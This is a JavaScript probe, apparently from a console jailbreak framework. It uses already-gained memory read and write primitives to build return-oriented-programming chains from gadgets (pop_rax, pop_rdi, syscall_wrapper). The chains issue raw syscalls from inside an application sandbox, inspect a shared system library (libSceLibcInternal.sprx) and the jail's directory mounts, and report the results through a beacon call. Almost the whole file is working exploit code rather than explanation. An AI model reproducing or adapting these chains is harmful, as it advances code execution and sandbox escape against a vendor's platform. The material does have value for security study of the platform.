// probe200 — is the jail's common/lib a shared system-library tree, and is the
// on-disk library a plain ELF (mappable) or a SELF wrapper?
//
//   round 0: randomized_path(0, pbuf, &len)
//   round 1: pbuf += "/common/lib/libSceLibcInternal.sprx"; open; fstat;
//            read(0x40); fstatfs; close
//   round 2: pbuf += "/common"; open(O_DIRECTORY); fstat; close
//   round 3: pbuf += "";       open(O_DIRECTORY); fstat; close
//
// st_dev differs between <random> and <random>/common => mount (shared tree).
// st_size 2,083,992 and a large (PFS/m2bfs) st_ino => the system library.
// hdr[0..3] = 7f 45 4c 46 => plain ELF (loader maps it); SCE\0 => SELF wrapper.
const p200_SYS_OPEN = 5;
const p200_SYS_CLOSE = 6;
const p200_SYS_READ = 3;
const p200_SYS_FSTAT = 0xbd;
const p200_SYS_FSTATFS = 397;
const p200_SYS_LSEEK = 0x1de;
const p200_SYS_RANDOMIZED_PATH = 0x25a;
const p200_O_RDONLY = 0;
const p200_O_DIRECTORY = 0x20000;

globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;

let p200_pbuf = 0;
let p200_lenptr = 0;
let p200_st = 0;
let p200_fs = 0;
let p200_hdr = 0;
let p200_st_common = 0;
let p200_st_dir = 0;
let p200_fd = 0;
let p200_size = 0;

const p200_SUFFIX = '/common/lib/libSceLibcInternal.sprx';

function p200_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p200_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p200_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p200_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p200_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p200_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

// rdi = *(u64*)p200_fd ; then the call.
function p200_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p200_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p200_open(T, flags, stbuf, tag) {
  const raw = p200_call(T, p200_SYS_OPEN, [p200_pbuf, flags]);
  raw.push(T.pop_rdi, p200_fd, T.store_rax);
  return { raw, tag };
}

function poc_prepare() {
  p200_pbuf = malloc(0x100);
  p200_lenptr = malloc(4);
  p200_st = malloc(0x100);
  p200_fs = malloc(0x200);
  p200_hdr = malloc(0x40);
  p200_st_common = malloc(0x100);
  p200_st_dir = malloc(0x100);
  p200_fd = malloc(8);
  p200_size = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p200_pbuf + i, 0);
  write32(p200_lenptr, 0);
  for (let i = 0; i < 0x100; i++) {
    write8(p200_st + i, 0);
    write8(p200_st_common + i, 0);
    write8(p200_st_dir + i, 0);
  }
  for (let i = 0; i < 0x200; i++) write8(p200_fs + i, 0);
  for (let i = 0; i < 0x40; i++) write8(p200_hdr + i, 0);
  write64(p200_fd, 0);
  write64(p200_size, 0);

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p200_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p200_pbuf, p200_lenptr], tag: 'randomized_path' },
    ];
  }

  if (round === 1) {
    return [
      p200_write_string_raw(T, p200_pbuf + 10, p200_SUFFIX),
      p200_open(T, p200_O_RDONLY, p200_st, 'open_lib'),
      { raw: p200_fd_call(T, p200_SYS_FSTAT, [T.pop_rsi, p200_st]), tag: 'fstat_lib' },
      { raw: p200_fd_call(T, p200_SYS_LSEEK, [T.pop_rsi, 0, T.pop_rdx, 2]), tag: 'lseek_end' },
      { raw: [T.pop_rdi, p200_size, T.store_rax], tag: 'save_size' },
      { raw: p200_fd_call(T, p200_SYS_READ, [T.pop_rsi, p200_hdr, T.pop_rdx, 0x40]), tag: 'read_hdr' },
      { raw: p200_fd_call(T, p200_SYS_FSTATFS, [T.pop_rsi, p200_fs]), tag: 'fstatfs_lib' },
      { raw: p200_fd_call(T, p200_SYS_CLOSE, []), tag: 'close_lib' },
    ];
  }

  if (round === 2) {
    return [
      p200_write_string_raw(T, p200_pbuf + 10, '/common'),
      p200_open(T, p200_O_RDONLY | p200_O_DIRECTORY, p200_st_common, 'open_common'),
      { raw: p200_fd_call(T, p200_SYS_FSTAT, [T.pop_rsi, p200_st_common]), tag: 'fstat_common' },
      { raw: p200_fd_call(T, p200_SYS_CLOSE, []), tag: 'close_common' },
    ];
  }

  return [
    p200_write_string_raw(T, p200_pbuf + 10, '\0'),
    p200_open(T, p200_O_RDONLY | p200_O_DIRECTORY, p200_st_dir, 'open_appdir'),
    { raw: p200_fd_call(T, p200_SYS_FSTAT, [T.pop_rsi, p200_st_dir]), tag: 'fstat_appdir' },
    { raw: p200_fd_call(T, p200_SYS_CLOSE, []), tag: 'close_appdir' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 4;
}

function poc_finish() {
  let magic = '';
  for (let i = 0; i < 4; i++) magic += ('00' + p200_u32(p200_hdr + i).toString(16)).slice(-2);
  beacon(
    'P200',
    `len=${p200_u32(p200_lenptr)}|lib_dev=0x${p200_u64(p200_st).toString(16)}|lib_ino=0x${p200_u64(p200_st + 8).toString(16)}|lib_size=0x${p200_u64(p200_st + 0x48).toString(16)}/0x${p200_u64(p200_st + 0x58).toString(16)}|lseek_size=0x${p200_u64(p200_size).toString(16)}|magic=${magic}|common_dev=0x${p200_u64(p200_st_common).toString(16)}|common_ino=0x${p200_u64(p200_st_common + 8).toString(16)}|dir_dev=0x${p200_u64(p200_st_dir).toString(16)}|dir_ino=0x${p200_u64(p200_st_dir + 8).toString(16)}`,
  );
}
